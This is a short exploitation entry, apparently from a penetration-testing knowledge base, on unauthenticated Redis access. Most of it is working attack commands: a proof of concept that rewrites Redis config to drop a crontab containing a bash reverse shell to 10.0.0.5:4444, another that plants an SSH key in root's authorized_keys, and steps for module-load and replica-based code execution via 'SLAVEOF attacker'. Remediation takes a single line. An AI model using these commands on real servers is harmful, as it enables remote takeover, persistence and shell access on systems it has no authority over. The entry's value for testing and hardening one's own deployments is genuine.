---
title: Redis Unauthorized Access (File Write / Module Load / Master-Slave Replication)
cve: No single CVE (CVE-2022-0543 is a Debian-specific case)
severity: critical
cvss: 9.8
product: Redis
versions: Any (no auth + exposed)
ports: 6379, 6380
keywords: redis, unauth, config-set, rdb, cron, module-load, replica
verified: false
sources: Compiled from public materials (business logic / implementation / configuration flaw class, no CVE; references at end of document)
---

## Fingerprinting

```bash
redis-cli -h target -p 6379 INFO
redis-cli -h target -p 6379 CONFIG GET dir
```

A response containing `redis_version` indicates unauthorized access.

## Prerequisites

- Port 6379 reachable and `requirepass` empty; the Redis process user has write access to the target directory.

## PoC

```bash
# 1) Detection
redis-cli -h target CONFIG GET dir
redis-cli -h target CONFIG GET dbfilename

# 2) Write crontab (Linux)
redis-cli -h target CONFIG SET dir /var/spool/cron/
redis-cli -h target CONFIG SET dbfilename root
redis-cli -h target SET x "\n\n*/1 * * * * bash -i >& /dev/tcp/10.0.0.5/4444 0>&1\n\n"
redis-cli -h target SAVE

# 3) Write SSH key
redis-cli -h target CONFIG SET dir /root/.ssh/
redis-cli -h target CONFIG SET dbfilename authorized_keys
redis-cli -h target SET x "\n\nssh-rsa AAAA... \n\n"
redis-cli -h target SAVE
```

## Exploitation Steps

1. Use `INFO` to confirm the version and that `CONFIG` is available (if `CONFIG` is disabled in some versions, fall back to `SLAVEOF`/`MODULE`).
2. Before writing files, use `CONFIG GET dir` to confirm a writable directory; after `SAVE`, verify the file (via `redis-cli GET` or by reading it directly).
3. Windows targets: write a startup item under `C:\Windows\Temp\` or `C:\Users\<u>\.ssh\authorized_keys`.
4. Load a module (4.x+): `MODULE LOAD /path/exp.so` → `system.exec 'id'` (RedisModules-ExecuteCommand).
5. Master-slave replication RCE: `SLAVEOF attacker 6379` + `MODULE LOAD`; most reliable when outbound connections are restricted and file writes are limited.
6. Cleanup: restore with `CONFIG SET dir /tmp`, delete written files, `MODULE UNLOAD`.

## Remediation and Mitigation

- Set `requirepass` + `rename-command CONFIG ""`; restrict 6379 to internal networks only; enable `protected-mode yes` and do not bind to 0.0.0.0.

## References

- Redis security advisory; CVE-2022-0543 (Lua sandbox escape in Debian packaging).
